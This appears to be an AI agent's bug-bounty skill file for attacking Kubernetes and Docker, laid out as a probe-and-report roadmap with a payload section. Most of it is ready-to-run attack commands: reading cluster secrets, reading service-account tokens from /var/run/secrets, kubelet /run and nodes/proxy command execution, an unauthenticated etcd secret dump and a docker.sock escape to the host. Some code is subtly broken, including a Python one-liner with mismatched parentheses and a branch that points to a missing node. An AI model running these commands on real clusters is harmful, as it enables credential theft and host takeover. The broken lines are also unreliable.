---
name: hunt-k8s
description: "Hunt Kubernetes & Docker — API anonymous access, kubelet 10250 exec (SPDY/WebSocket, NOT plain POST) and the simpler /run primitive, etcd 2379 unauth, dashboard skip-login, RBAC misconfig, secret/SA-token abuse, docker.sock host escape, runc/container-escape (Leaky Vessels CVE-2024-21626), API-server-mediated nodes/proxy RCE, EphemeralContainers node-shell, bound/projected SA-token audience+expiry abuse, admission-controller bypass, Helm/Tiller remnants. Use when target runs containerized infra, exposes K8s ports (6443/10250/10255/2379/8443), or cloud metadata reveals K8s service accounts."
sources: hackerone_public, cve_database, kubernetes_security_research, portswigger_research
report_count: 13
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "K8s ports 6443/10250/10255/2379/8443 open"
  - "Target runs containerized infrastructure"
  - "Cloud metadata reveals K8s service accounts"
  - "State-changing actions: cluster-admin role, privileged container create, host file read"
requires:
  - "Access to API server or kubelet endpoints"
  - "Ability to send HTTP requests from target or adjacent network"
  - "Valid TLS certificates for HTTPS endpoints (6443/10250)"
skip_if:
  - "Target is API-only without container orchestration"
  - "All sensitive endpoints require authentication without bypass vectors"
  - "etcd encryption enabled for all secrets"
related_skills:
  hunt-etcd: "Unauth etcd access for credential dumping"
  hunt-rbac: "RBAC misconfiguration for privilege escalation"
  hunt-ssrf: "Cloud metadata pivot to K8s credentials"

## GRAPH

### 1. FINGERPRINT_PORTS
type: probe
action: "Scan for K8s ports and fingerprint cluster version"
run: |
  nmap -sV -p "443,6443,8443,10250,10255,2379" $TARGET
  curl -sk "https://$TARGET:6443/version"
pass: "K8s ports detected and version accessible" → 2. CHECK_ANON_ACCESS
fail: "No K8s ports detected" → 5. SKIP
note: "GitVersion from /version endpoint gates CVE applicability"

### 2. CHECK_ANON_ACCESS
type: detect
action: "Verify anonymous API access via SelfSubjectReview"
run: |
  curl -sk "$SRV/apis/authentication.k8s.io/v1/selfsubjectreviews" -X POST \
    -H "Content-Type: application/json" \
    -d "{\"apiVersion\":\"authentication.k8s.io/v1\",\"kind\":\"SelfSubjectReview\"}"
  curl -sk "$SRV/apis/authorization.k8s.io/v1/selfsubjectrulesreviews" -X POST \
    -H "Content-Type: application/json" \
    -d "{\"kind\":\"SelfSubjectRulesReview\",\"apiVersion\":\"authorization.k8s.io/v1\",\"spec\":{\"namespace\":\"default\"}}"
pass: "Anonymous access confirmed and rules show privileged verbs" → 3. READ_SECRET_PROOF
fail: "Anonymous access blocked" → 4. TRY_TOKEN_ACCESS
note: "200 with empty items is NOT cluster-admin"

### 3. READ_SECRET_PROOF
type: probe
action: "Read a secret to prove impact"
run: |
  curl -sk "$SRV/api/v1/secrets" | python3 -c "import sys,json;d=json.load(sys.stdin);print(len(d.get('items',[]),'secrets')"
  # echo '<base64>' | base64 -d
pass: "Secret data read successfully" → 6. WRITE_FINDING
fail: "Cannot read secrets" → 5. NOT_VULNERABLE
note: "Redact sensitive values before reporting"

### 4. TRY_TOKEN_ACCESS
type: detect
action: "Try with discovered SA token if available"
run: |
  TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
  curl -sk "$SRV/api/v1/namespaces/default/secrets" -H "Authorization: Bearer $TOKEN"
pass: "Token access yields additional secrets" → 6. WRITE_FINDING
fail: "Token access denied" → 5. NOT_VULNERABLE
note: "Check token audience and expiry before claiming impact"

### 5. NOT_VULNERABLE
type: report
severity: none
action: "No actionable K8s vulnerability found"
run: "echo 'No exploit path identified'"

### 6. WRITE_FINDING
type: report
severity: Critical
title: "K8s {finding} on {endpoint}"
evidence:
  - "Command output or API response showing access"
  - "SelfSubjectRulesReview showing privileged verbs"
  - "Proof of secret read or host compromise"
note: "Include specific CVE if version vulnerable"

## PAYLOADS

### API Anonymous Access
```bash
curl -sk "$SRV/apis/authorization.k8s.io/v1/selfsubjectaccessreviews" -X POST \
  -H "Content-Type: application/json" \
  -d "{\"kind\":\"SelfSubjectAccessReview\",\"apiVersion\":\"authorization.k8s.io/v1\",\"spec\":{\"resourceAttributes\":{\"verb\":\"create\",\"resource\":\"secrets\"}}}"
```

### Kubelet /run RCE
```bash
curl -sk -X POST "https://$TARGET:10250/run/default/pod/app" -d "cmd=id"
```

### API-Server-Mediated RCE
```bash
curl -sk -X POST -H "Authorization: Bearer $TOKEN" \
  "$SRV/api/v1/nodes/$NODE/proxy/run/default/pod/app" -d "cmd=id"
```

### etcd Secret Dump
```bash
ETCDCTL_API=3 etcdctl --endpoints=http://$TARGET:2379 get /registry/secrets --prefix
```

### Docker.sock Escape
```bash
curl -s --unix-socket /var/run/docker.sock -X POST http://localhost/v1.41/containers/create \
  -d "{\"Image\":\"alpine\",\"Cmd\":[\"cat\",\"/host/etc/hostname\"],\"HostConfig\":{\"Binds\":[\"/:\/host\"],\"Privileged\":true}}"
```

## VALIDATION

Before reporting, confirm ALL three:
1. The exploit actually executes or reads data in the target environment (not just theoretical access)
2. A sensitive action completes: secret read, host command execution, or cluster modification
3. Evidence is captured: command output, API response, or file content from the target system

False positives:
- Anonymous list access without secret read = Low/Info (no impact)
- Token with wrong audience cannot access API = not vulnerable
- etcd TLS handshake only = not unauth access
- /exec returning 302 without stream follow = not RCE

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| API anonymous cluster-admin | hunt-rbac | Full cluster compromise via role binding |
| Kubelet /run RCE | hunt-k8s-tokens | Steal SA token → API escalation |
| etcd unauth access | hunt-etcd | Extract all cluster credentials |
| docker.sock exposure | hunt-host-escape | Host root from container |
| nodes/proxy token | hunt-k8s-proxy | Node-wide RCE without direct kubelet access |
| EphemeralContainers | hunt-priv-esc | Pod → node → host escalation |

## REFERENCES

- HackerOne Public Reports (multiple K8s RCE findings)
- CVE-2018-1002105 (API server proxy escalation)
- CVE-2024-21626 (Leaky Vessels runc escape)
- CVE-2022-3294 (API server node proxy SSRF)
- Kubernetes Security Research documentation
- PortSwigger research on admission controller bypasses
---